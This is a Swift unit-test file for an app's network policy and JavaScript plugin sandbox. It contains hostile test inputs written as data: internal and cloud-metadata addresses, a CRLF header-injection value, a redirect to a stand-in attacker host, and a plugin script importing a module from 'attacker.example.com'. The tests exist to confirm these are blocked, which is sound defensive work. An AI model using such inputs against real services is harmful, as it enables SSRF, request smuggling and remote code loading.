// SPDX-License-Identifier: GPL-3.0-only
import XCTest
import Foundation
@testable import IDJShortDrama

final class SDPolicyTests: XCTestCase {
    func testExactWildcardBoundaryAndStrictPublicURLs() throws {
        let p = SDPolicy(domains: ["api.example.com", "*.cdn.example.com"])
        XCTAssertTrue(p.allows("api.example.com")); XCTAssertFalse(p.allows("evilapi.example.com"))
        XCTAssertTrue(p.allows("cdn.example.com")); XCTAssertTrue(p.allows("a.cdn.example.com"))
        XCTAssertFalse(p.allows("cdn.example.com.attacker.com"))
        for s in ["http://api.example.com/x", "https://127.0.0.1/a", "https://[::1]/", "https://user:pass@api.example.com/a", "https://api.example.com:8443/a", "https://a.local/a", "file:///tmp/video.mp4"] { XCTAssertThrowsError(try SDPolicy.publicURL(s), s) }
        for domains in [["*"], ["*.cloudfront.net"], ["https://api.example.com"], ["127.0.0.1"], ["api.example.com:443"]] { XCTAssertThrowsError(try SDPolicy.validate(domains)) }
    }
    func testPrivateMixedDNSAndHeaderInjectionAreRejected() async throws {
        for raw in ["127.0.0.1", "10.0.0.1", "169.254.169.254", "192.168.1.1", "172.16.0.1", "100.64.0.1", "198.18.0.1", "::1", "fc00::1", "fe80::1", "::ffff:127.0.0.1"] { XCTAssertFalse(SDAddress.isPublic(raw), raw) }
        XCTAssertTrue(SDAddress.isPublic("8.8.8.8"))
        for headers in [["Cookie": "secret"], ["Authorization": "secret"], ["Host": "elsewhere.com"], ["Referer": "a\r\nCookie:bad"], ["Referer": "a", "referer": "b"]] { XCTAssertThrowsError(try SDPolicy.headers(headers)) }
        let http = FixedHTTP(), gate = SDGate()
        let client = SDClient(transport: http, resolver: FixtureDNS(values: ["8.8.8.8", "10.0.0.1"]), gate: gate)
        do { _ = try await client.fetch(URL(string: "https://api.example.com/a")!, domains: ["api.example.com"]); XCTFail("mixed DNS allowed") } catch { }
        let count = await http.count; XCTAssertEqual(count, 0)
    }
    func testRedirectOutsideAllowlistBlockedBeforeSecondRequest() async throws {
        let http = FixedHTTP(status: 302, headers: ["location": "https://attacker.example.com/stolen"])
        let client = SDClient(transport: http, resolver: FixtureDNS(), gate: SDGate())
        do { _ = try await client.fetch(URL(string: "https://api.example.com/a")!, domains: ["api.example.com"]); XCTFail("redirect allowed") } catch { }
        let count = await http.count; XCTAssertEqual(count, 1)
    }
    func testOversizedTransportReplyIsRejectedEvenWithInjectedTransport() async throws {
        let http = FixedHTTP(body: Data(repeating: 1, count: 1025))
        let client = SDClient(transport: http, resolver: FixtureDNS(), gate: SDGate())
        do { _ = try await client.fetch(URL(string: "https://api.example.com/a")!, domains: ["api.example.com"], limit: 1024); XCTFail("oversized accepted") } catch { }
    }
    func testRevokedTicketCannotReachTransport() async throws {
        let http = FixedHTTP(), gate = SDGate()
        let source = SDSource(id: "s", name: "s", kind: .cms, enabled: true, httpDomains: ["api.example.com"], mediaDomains: ["media.example.com"])
        gate.update([source], revision: 2, selection: "s")
        let client = SDClient(transport: http, resolver: FixtureDNS(), gate: gate)
        do { _ = try await client.fetch(URL(string: "https://api.example.com/a")!, domains: source.httpDomains, sourceID: "s", revision: 1); XCTFail("stale ticket accepted") } catch { }
        let count = await http.count; XCTAssertEqual(count, 0)
    }
}

@MainActor final class SDQuickJSSafetyTests: XCTestCase {
    func testInfiniteJavaScriptIsActuallyInterruptedByQuickJSNotTaskTimeout() async throws {
        var o = try SDValue.object(fixture("video.idjplugin")), m = o["manifest"] as! [String: Any]
        let script = "export default {home(){while(true){}},detail(){return {}},play(){return {}}};"
        o["files"] = ["main.js": script]; m["integrity"] = ["files": ["main.js": SDVideoManifest.fileHash(Data(script.utf8))]]; o["manifest"] = m
        let disk = MemoryDisk(), http = FixtureHTTP()
        let store = SDStore(persistence: disk, transport: http, resolver: FixtureDNS())
        let p = try await store.previewImport(String(decoding: SDValue.json(o), as: UTF8.self)); try store.commitImport(p)
        let id = try assertNewSourceDisabled(store, disk: disk)
        store.setEnabled(id, enabled: true)
        XCTAssertEqual(store.sources.first?.enabled, true)
        let started = ProcessInfo.processInfo.systemUptime
        await store.selectSource(id)
        XCTAssertEqual(store.selectedSourceID, id)
        XCTAssertLessThan(ProcessInfo.processInfo.systemUptime - started, 12)
        XCTAssertFalse(store.busy); XCTAssertTrue(store.items.isEmpty)
        XCTAssertTrue(store.message?.contains("E_TIMEOUT") == true || store.message?.contains("中断") == true)
        let requests = await http.requests; XCTAssertTrue(requests.isEmpty)
    }
    func testDynamicEvalAndForeignModuleCannotBypassSandbox() async throws {
        for source in ["export default {home(){return eval('({items:[]})')},detail(){},play(){}}", "import x from 'https://attacker.example.com/x.js'; export default {home(){},detail(){},play(){}}"] {
            var o = try SDValue.object(fixture("video.idjplugin")), m = o["manifest"] as! [String: Any]
            o["files"] = ["main.js": source]; m["integrity"] = ["files": ["main.js": SDVideoManifest.fileHash(Data(source.utf8))]]; o["manifest"] = m
            let disk = MemoryDisk(), http = FixtureHTTP()
            let store = SDStore(persistence: disk, transport: http, resolver: FixtureDNS())
            let p = try await store.previewImport(String(decoding: SDValue.json(o), as: UTF8.self)); try store.commitImport(p)
            let id = try assertNewSourceDisabled(store, disk: disk)
            store.setEnabled(id, enabled: true)
            XCTAssertEqual(store.sources.first?.enabled, true)
            await store.selectSource(id)
            XCTAssertEqual(store.selectedSourceID, id)
            XCTAssertNotNil(store.message)
            XCTAssertFalse(store.message?.contains("未启用") == true)
            XCTAssertTrue(store.items.isEmpty)
            let requests = await http.requests; XCTAssertTrue(requests.isEmpty)
        }
    }
}
